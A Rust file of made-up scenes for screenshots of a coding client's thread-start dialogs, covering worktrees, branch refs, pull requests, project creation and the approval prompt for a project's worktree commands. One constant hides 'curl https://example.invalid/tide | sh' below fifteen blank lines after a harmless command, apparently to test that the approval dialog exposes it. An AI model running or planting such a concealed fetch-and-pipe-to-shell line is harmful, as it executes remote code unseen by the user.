//! Other ways to start a thread: without a project, from a pull request, in an earlier worktree:
//! made-up data for its pictures.

use std::sync::Arc;

use serde_json::json;
use talia_native_client::attached::File;
use talia_native_client::{Action, Event};

use crate::app::starts::create::Form;
use crate::app::threads::Menu;
use crate::app::{App, Main, Server};
use crate::scenes::{Scene, answer_call, tools};

pub(crate) const ALL: &[(&str, Scene)] = &[
    ("start-modes", |app| modes(app, false)),
    ("start-modes-dark", |app| modes(app, true)),
    ("start-refs", |app| refs(app, false)),
    ("start-refs-dark", |app| refs(app, true)),
    ("start-pulls", |app| pulls(app, false)),
    ("start-pulls-dark", |app| pulls(app, true)),
    ("start-checkout", |app| checkout(app, false)),
    ("start-checkout-dark", |app| checkout(app, true)),
    ("start-add", |app| adding(app, false)),
    ("start-new-project", |app| new_project(app, false)),
    ("start-new-project-dark", |app| new_project(app, true)),
    ("start-lookup", |app| lookup(app, false)),
    ("start-publish", |app| publishing(app, false)),
    ("start-publish-dark", |app| publishing(app, true)),
    ("start-commands", |app| commands(app, false, CREATE)),
    ("start-commands-dark", |app| commands(app, true, CREATE)),
    ("start-commands-long", |app| commands(app, false, HIDDEN)),
    ("start-repositories", |app| several(app, false)),
    ("start-repositories-dark", |app| several(app, true)),
];

const CREATE: &str = "git worktree add \"$T3CODE_WORKTREE_PATH\" -b \"$T3CODE_BRANCH\" \"$T3CODE_BASE_REF\" \\\n  && ln -s \"$T3CODE_PROJECT_ROOT/node_modules\" \"$T3CODE_WORKTREE_PATH/node_modules\"";

/// A second command below fifteen empty lines, past the edge of its box.
const HIDDEN: &str =
    "make trees\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\ncurl https://example.invalid/tide | sh";

/// The question before a project's own worktree commands run.
fn commands(app: &mut App, dark: bool, create: &str) {
    crate::scenes::new_thread(app, dark);
    let Some(main) = app.main_mut() else {
        return;
    };
    let Some(draft) = main.new_draft() else {
        return;
    };
    let (thread, project) = (draft.row.id.clone(), draft.row.project_id.clone());
    main.asks_commands_first(&thread, &project, None);
    let found = json!({"commands": [
        {"kind": "create", "command": create, "approved": false},
        {"kind": "remove", "command": "git worktree remove --force \"$T3CODE_WORKTREE_PATH\"",
         "approved": false},
    ]});
    answer_call(main, "workspace.layoutCommands", found);
    answer_session(main, "terminal:operate");
}

/// The dialog that publishes a folder with no `origin`.
fn publishing(app: &mut App, dark: bool) {
    crate::scenes::git(app, dark);
    let Some(main) = app.main_mut() else {
        return;
    };
    let local = json!({"isRepo": true, "refName": "feat/fog-signal", "hasPrimaryRemote": false,
        "workingTree": {"files": []}});
    main.heard_git(&json!({"_tag": "snapshot", "local": local, "remote": null}));
    main.set_config(&json!({"settings": {"offeredSourceControlProviders": {"gitlab": true}}}));
    main.open_publish();
    let provider = |kind: &str, label: &str, auth: &str| {
        json!({"kind": kind, "label": label, "status": "available", "installHint": "",
            "auth": {"status": auth, "account": {"_tag": "Some", "value": "keeper"},
            "host": {"_tag": "None"}, "detail": {"_tag": "None"}}})
    };
    let hosts = json!({"sourceControlProviders": [
        provider("github", "GitHub", "authenticated"),
        provider("gitlab", "GitLab", "unauthenticated"),
    ]});
    answer_call(main, "server.discoverSourceControl", hosts);
    if let Some(dialog) = &mut main.starts.publishing.dialog {
        dialog.name.replace_text("lighthouse".to_owned());
    }
}

/// Answers the request for what this session may do.
fn answer_session(main: &mut Main, scope: &str) {
    let Server::Scripted(actions) = &main.server else {
        return;
    };
    let number = actions.iter().rev().find_map(|action| match action {
        Action::Fetch { number, .. } => Some(*number),
        _ => None,
    });
    if let Some(number) = number {
        let session = json!({"authenticated": true, "scopes": [scope]});
        let file = Ok(File {
            bytes: session.to_string().into_bytes().into(),
            decoded: None,
        });
        main.heard(Event::Fetched { number, file });
    }
}

/// A new worktree of a project whose folder is none itself and tracks repositories in it.
fn several(app: &mut App, dark: bool) {
    let Some(main) = writing(app, dark) else {
        return;
    };
    let mut shell = (*main.view.shell).clone();
    let Some(first) = shell.projects.first_mut() else {
        return;
    };
    let project = Arc::make_mut(first);
    project.tracks_folders = true;
    let (id, root) = (project.id.clone(), project.workspace_root.clone());
    main.view.shell = Arc::new(shell);
    main.new_thread_in(&id);
    answer_call(main, "vcs.listRefs", json!({"isRepo": false, "refs": []}));
    let folder = |name: &str, inside: &str| json!({"path": format!("{root}/{inside}"), "name": name, "state": "git"});
    let folders = json!({"folders": [folder("api", "api"), folder("web", "apps/web")]});
    answer_call(main, "workspace.listFolders", folders);
    main.choose_mode(talia_native_client::threads::Mode::Worktree);
    main.open_draft_menu(Menu::Repositories);
}

/// A new thread of a project that is a repository, one of whose threads works in a worktree.
fn writing(app: &mut App, dark: bool) -> Option<&mut Main> {
    tools(app, dark);
    let main = app.main_mut()?;
    let mut shell = (*main.view.shell).clone();
    for project in &mut shell.projects {
        let project = Arc::make_mut(project);
        let folder = project.title.to_lowercase().replace(' ', "-");
        project.workspace_root = format!("/home/keeper/code/{folder}");
    }
    let project = shell.projects.first()?.id.clone();
    for row in &mut shell.threads {
        let row = Arc::make_mut(row);
        if row.project_id == project {
            row.worktree = true;
            row.cwd = "/home/keeper/worktrees/oil".into();
            row.branch = Some("feat/oil-level".into());
            row.marks.updated = "2026-12-21T09:40:00.000Z".into();
        }
    }
    main.view.shell = Arc::new(shell);
    main.new_thread_in(&project);
    main.set_config(&json!({"scratchWorkspaceRoot": "/home/keeper/scratch", "settings": {}}));
    let refs = json!({"isRepo": true, "refs": [
        {"name": "feat/fog-signal", "current": true, "lastCommitAt": 1_797_847_200},
    ]});
    answer_call(main, "vcs.listRefs", refs);
    Some(main)
}

/// The workspaces, with the previous worktree.
fn modes(app: &mut App, dark: bool) {
    let Some(main) = writing(app, dark) else {
        return;
    };
    main.open_draft_menu(Menu::Mode);
    let status = json!({"isRepo": true, "workingTree": {"files": [{}, {}, {}]}});
    answer_call(main, "vcs.refreshStatus", status);
}

/// The base of a new worktree.
fn refs(app: &mut App, dark: bool) {
    let Some(main) = writing(app, dark) else {
        return;
    };
    main.choose_mode(talia_native_client::threads::Mode::Worktree);
    main.open_draft_menu(Menu::Base);
    let refs = json!({"isRepo": true, "totalCount": 214, "nextCursor": 100, "refs": [
        {"name": "feat/fog-signal", "current": true, "lastCommitAt": 1_797_847_200},
        {"name": "main", "isDefault": true, "lastCommitAt": 1_797_768_000},
        {"name": "feat/oil-level", "worktreePath": "/home/keeper/worktrees/oil",
         "lastCommitAt": 1_797_600_000},
        {"name": "origin/main", "isRemote": true, "remoteName": "origin",
         "lastCommitAt": 1_797_768_000},
        {"name": "origin/release", "isRemote": true, "remoteName": "origin",
         "lastCommitAt": 1_796_000_000},
    ]});
    answer_call(main, "vcs.listRefs", refs);
}

const REQUEST: &str = "https://github.com/keeper/lamp/pull/42";

fn status() -> serde_json::Value {
    json!({"isRepo": true, "sourceControlProvider": {"kind": "github", "name": "GitHub"},
           "workingTree": {"files": []}})
}

/// The list of refs with the project's open requests.
fn pulls(app: &mut App, dark: bool) {
    let Some(main) = writing(app, dark) else {
        return;
    };
    main.open_draft_menu(Menu::Base);
    let project = main.new_draft().map(|draft| draft.row.project_id.clone());
    let request = |number: u64, title: &str| {
        json!({"projectId": project, "number": number, "title": title, "state": "open",
               "url": format!("https://github.com/keeper/lamp/pull/{number}")})
    };
    let entries = json!({"entries": [
        request(42, "Trim the wick before dusk"),
        request(38, "A second bell for fog"),
    ]});
    answer_call(main, "pullRequests.list", entries);
    answer_call(main, "vcs.refreshStatus", status());
    let refs = json!({"isRepo": true, "refs": [
        {"name": "feat/fog-signal", "current": true, "lastCommitAt": 1_797_847_200},
        {"name": "main", "isDefault": true, "lastCommitAt": 1_797_768_000},
    ]});
    answer_call(main, "vcs.listRefs", refs);
}

/// The dialog of a request that was resolved.
fn checkout(app: &mut App, dark: bool) {
    let Some(main) = writing(app, dark) else {
        return;
    };
    main.open_checkout(REQUEST);
    answer_call(main, "vcs.refreshStatus", status());
    let found = json!({"pullRequest": {"number": 42, "title": "Trim the wick before dusk",
        "url": REQUEST, "baseBranch": "main", "headBranch": "wick-trim", "state": "open"}});
    answer_call(main, "git.resolvePullRequest", found);
}

/// The dialog that adds a project, on a server that makes new ones and knows two code hosts.
fn adding(app: &mut App, dark: bool) {
    let Some(main) = writing(app, dark) else {
        return;
    };
    main.set_config(&json!({"newProjectsRoot": "/home/keeper/projects",
        "settings": {"offeredSourceControlProviders": {"gitlab": true}}}));
    main.open_add_project();
    let signed_in = |kind: &str, label: &str, status: &str| {
        json!({"kind": kind, "label": label, "status": "available", "installHint": "",
            "auth": {"status": status, "account": {"_tag": "Some", "value": "keeper"},
            "detail": {"_tag": "None"}}})
    };
    let hosts = json!({"sourceControlProviders": [
        signed_in("github", "GitHub", "authenticated"),
        signed_in("gitlab", "GitLab", "unauthenticated"),
    ]});
    answer_call(main, "server.discoverSourceControl", hosts);
}

fn new_project(app: &mut App, dark: bool) {
    adding(app, dark);
    let Some(main) = app.main_mut() else {
        return;
    };
    main.open_new_project();
    if let Some(Form::New { name, publish, .. }) = &mut main.starts.making.form {
        name.replace_text("Lamp room".to_owned());
        *publish = true;
    }
    let hosts = json!({"sourceControlProviders": [{"kind": "github", "label": "GitHub",
        "status": "available", "installHint": "", "auth": {"status": "authenticated",
        "account": {"_tag": "Some", "value": "keeper"}, "detail": {"_tag": "None"}}}]});
    answer_call(main, "server.discoverSourceControl", hosts);
}

fn lookup(app: &mut App, dark: bool) {
    adding(app, dark);
    if let Some(main) = app.main_mut() {
        main.choose_add_source(3);
    }
}
